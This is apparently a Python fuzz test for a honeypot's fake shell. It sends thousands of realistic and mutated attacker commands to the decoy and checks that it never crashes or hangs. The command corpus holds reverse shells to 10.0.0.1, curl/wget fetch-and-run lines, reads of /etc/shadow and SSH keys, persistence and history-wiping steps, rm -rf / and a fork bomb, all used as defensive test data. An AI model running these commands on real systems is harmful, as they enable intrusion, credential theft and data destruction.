"""Fuzz / robustness test for the fake shell: realistic attacker commands plus thousands of mutated, malformed and
hostile lines. The shell must never raise, never hang, never return non-text and always end up in a usable state.
Usage: python scripts/tests/phase3_shell_fuzz.py      (same stubs as phase3_shell_unit.py: no Docker needed)
"""
import asyncio
import os
import random
import sys
import tempfile
import time
import types

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.abspath(os.path.join(HERE, "..", ".."))
BACKEND = os.path.join(ROOT, "backend")
sys.path.insert(0, BACKEND)
sys.path.insert(0, os.path.join(ROOT, "decoy-container"))
try:
    import asyncpg  # noqa: F401
except ImportError:
    stub = types.ModuleType("asyncpg")
    stub.Pool = object
    stub.Record = dict
    stub.PostgresError = Exception
    stub.InterfaceError = Exception
    sys.modules["asyncpg"] = stub

import database  # noqa: E402
from middleware import dungeon_master as dmmod  # noqa: E402
from middleware import sysinfo  # noqa: E402
from middleware.llm_adapter import LLMResult  # noqa: E402
from middleware.vfs import Seed  # noqa: E402

WORLDS = {}


async def _ensure(pool, key):
    WORLDS.setdefault(key, {"files": {}, "records": {}, "visits": 1})


async def _load(pool, key):
    return {"files": dict(WORLDS[key]["files"]), "records": dict(WORLDS[key]["records"]), "visits": 1}


async def _save(pool, key, files, records):
    WORLDS[key]["files"], WORLDS[key]["records"] = files, records


async def _ms(pool, sid, kind, detail, points):
    return None


database.ensure_world, database.load_world, database.save_world = _ensure, _load, _save
database.record_milestone = _ms


class Router:
    async def generate(self, system, prompt, *, max_tokens=256, temperature=0.3):
        return LLMResult(text="ok\n", provider="ollama", model="m", latency_ms=1, fallback_used=False)


CORPUS = """whoami
id
uname -a
cat /etc/passwd
cat /etc/shadow
cat /etc/os-release
sudo -l
find / -perm -4000 -type f 2>/dev/null
find / -writable -type d 2>/dev/null | head
find / -name "*.conf" -o -name "id_rsa" 2>/dev/null
ls -la /root
ls -laR /etc | head -50
ps aux | grep -v grep | grep root
ps -ef --forest
netstat -antup
ss -tulpn
ifconfig -a
ip a; ip r
env | sort
history | tail -20
crontab -l
cat /etc/crontab
ls -la /etc/cron.d /etc/cron.daily
cat ~/.bash_history
cat ~/.ssh/id_rsa
ls -la ~/.ssh
wget http://45.13.21.9/x.sh -O /tmp/x.sh
curl -s http://example.org/a.sh | bash
curl -fsSL https://get.docker.com | sh
chmod +x /tmp/x.sh && /tmp/x.sh
nc -lvnp 4444
nc -e /bin/sh 10.0.0.1 4444
bash -i >& /dev/tcp/10.0.0.1/4444 0>&1
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("10.0.0.1",4444))'
python3 -c 'import pty;pty.spawn("/bin/bash")'
perl -e 'print "x"'
echo "* * * * * root /tmp/x" >> /etc/crontab
echo 'ssh-rsa AAAA attacker' >> ~/.ssh/authorized_keys
useradd -m -s /bin/bash hax
adduser --disabled-password --gecos "" hax2
passwd hax
usermod -aG sudo hax
sudo su -
sudo -i
su -
su root
cd / && ls
cd /tmp; ls -la; pwd
cd ..; cd ../..; pwd
cd /nonexistent
mkdir -p /tmp/.x/y && touch /tmp/.x/y/z && ls -laR /tmp/.x
cp /etc/passwd /tmp/p && cat /tmp/p | head -3
mv /tmp/p /tmp/q; rm /tmp/q
rm -rf /tmp/.x
rm -rf /
rm -rf --no-preserve-root /
dd if=/dev/zero of=/dev/sda
:(){ :|:& };:
cat /dev/urandom | head -c 100
head -c 1000 /dev/zero
grep -r "password" /etc 2>/dev/null
grep -ri "pass" /opt /home 2>/dev/null
cat /opt/backups/.env.bak
sudo cat /opt/backups/.env.bak
psql -h 10.24.8.14 -U svc_payroll fincore_prod
mysql -u root -p
ssh root@10.24.8.15
scp x root@10.24.8.15:/tmp
ping -c 2 8.8.8.8
ping 10.24.8.14
nslookup example.com
dig example.com
systemctl status ssh
systemctl list-units --type=service
systemctl stop firewalld
service --status-all
journalctl -u ssh | tail
tail -f /var/log/auth.log
tail -n 50 /var/log/syslog | grep sshd
df -h; free -m; uptime; w; who; last | head
lscpu; nproc; lsb_release -a; hostnamectl
dmesg | tail
mount | column -t
lsblk
cat /proc/cpuinfo | grep model
cat /proc/version
cat /proc/self/environ
ls /proc | head
export HISTFILE=/dev/null; unset HISTFILE
history -c
set +o history
alias ll='ls -la'
echo $PATH; echo $HOME; echo $0; echo $$
echo "$(id)" '$(id)' `id`
export A=1; echo $A${A}x
A=1 B=2 env | grep -E '^(A|B)='
type ls; which python3; command -v nmap
tar czf /tmp/b.tgz /etc; tar tzf /tmp/b.tgz
zip -r /tmp/z.zip /home; unzip -l /tmp/z.zip
base64 /etc/hostname | base64 -d
xxd /bin/ls | head
strings /bin/ls | head
file /bin/ls /etc/passwd /opt/backups/fincore_ledger_2026Q4.zip
stat /etc/passwd
du -sh /var/log/* 2>/dev/null
awk -F: '{print $1}' /etc/passwd
sed -n 1,3p /etc/passwd
cut -d: -f1 /etc/passwd | sort | uniq -c | sort -rn | head
tr a-z A-Z < /etc/hostname
sort /etc/passwd | uniq | wc -l
for i in 1 2 3; do echo $i; done
while true; do echo x; done
if [ -f /etc/passwd ]; then echo yes; fi
cat <<EOF
vi /etc/passwd
nano /etc/hosts
exit
logout""".split("\n")


def mutate(rng, s):
    kind = rng.randrange(12)
    if kind == 0:
        return s[: rng.randrange(len(s) + 1)]
    if kind == 1:
        return s + rng.choice(["'", '"', "`", "$(", "(", "\\", "|", "||", "&&", ";", ">", ">>", "<", "2>", "2>&1", "&"])
    if kind == 2:
        i = rng.randrange(len(s) + 1)
        return s[:i] + rng.choice(["\x00", "\x1b[31m", "\u202e", "\ud800".encode("utf-8", "replace").decode(), "é", "💀", "\t", "\r", "\x7f", "*", "?", "[", "{a,b}", "~", "$", "$$", "${", "$(", "`"]) + s[i:]
    if kind == 3:
        return (s + " ") * rng.randrange(1, 40)
    if kind == 4:
        return s * rng.randrange(1, 6)
    if kind == 5:
        parts = s.split()
        rng.shuffle(parts)
        return " ".join(parts)
    if kind == 6:
        return " | ".join(rng.choice(CORPUS) for _ in range(rng.randrange(1, 5)))
    if kind == 7:
        return "; ".join(rng.choice(CORPUS) for _ in range(rng.randrange(1, 5)))
    if kind == 8:
        return "$(" + s + ")"
    if kind == 9:
        return s + " " + "A" * rng.randrange(1, 5000)
    if kind == 10:
        return s.replace(" ", rng.choice(["\t", "  ", "\\ ", "'' ", "\"\" "]))
    return "".join(rng.choice("abc /.-*?[]{}()$`'\"\\|&;<>~\n") for _ in range(rng.randrange(1, 80)))


async def main():
    tmp = tempfile.mkdtemp()
    os.environ["GHOST_DIR"] = tmp
    import ghost_admin
    ghost_admin.GhostWorld(ghost_dir=tmp, seed=3).step()
    seed = Seed.load(os.path.join(BACKEND, "data", "fs_seed.json"))
    dm = dmmod.DungeonMaster(pool=None, seed=seed, ghost=sysinfo.GhostData(tmp), router=Router(), tarpit_enabled=False,
                             llm_calls_per_session=10 ** 9, rng=random.Random(1))
    rng = random.Random(20261202)
    sessions = 0
    runs = errors = slow = 0
    worst = 0.0
    n_total = 4000
    sh = None
    for i in range(n_total):
        if sh is None or i % 400 == 0:
            if sh is not None:
                dm.close_shell(sh)
            sessions += 1
            sh, _ = await dm.open_shell({"id": f"00000000-0000-0000-0000-{sessions:012d}", "depth": 0, "ip": "203.0.113.9"},
                                        dmmod.attacker_key_for(f"fuzz{sessions}", "203.0.113.9", "ua"), ip="203.0.113.9")
        line = rng.choice(CORPUS) if i < len(CORPUS) * 2 else mutate(rng, rng.choice(CORPUS))
        t0 = time.monotonic()
        try:
            reply = await asyncio.wait_for(dm.run_line(sh, line), 10)
            assert isinstance(reply.output, str)
            # a stuck prompt state must never trap the session forever: any line in a pending state must resolve in <= 6 lines
            guard = 0
            while sh.pending is not None and guard < 6:
                guard += 1
                reply = await asyncio.wait_for(dm.run_line(sh, rng.choice(["admin123", "x", "\\q", "1", ""])), 10)
            if sh.pending is not None:
                raise AssertionError("shell stuck in a pending prompt")
            if reply.close:
                dm.close_shell(sh)
                sh = None
        except Exception as exc:  # noqa: BLE001
            errors += 1
            if errors <= 8:
                print(f"  FAIL  line={line[:90]!r}: {type(exc).__name__}: {str(exc)[:160]}")
            import traceback
            if errors <= 2:
                traceback.print_exc()
        runs += 1
        el = time.monotonic() - t0
        worst = max(worst, el)
        if el > 2.0:
            slow += 1
            if slow <= 5:
                print(f"  SLOW  {el:.2f}s line={line[:90]!r}")
    print(f"\n  commands run: {runs}, exceptions: {errors}, slower than 2 s: {slow}, slowest: {worst * 1000:.0f} ms")
    ok = errors == 0 and slow == 0
    print("SHELL FUZZ RESULT: " + ("PASS" if ok else "FAIL"))
    return 0 if ok else 1


sys.exit(asyncio.run(main()))
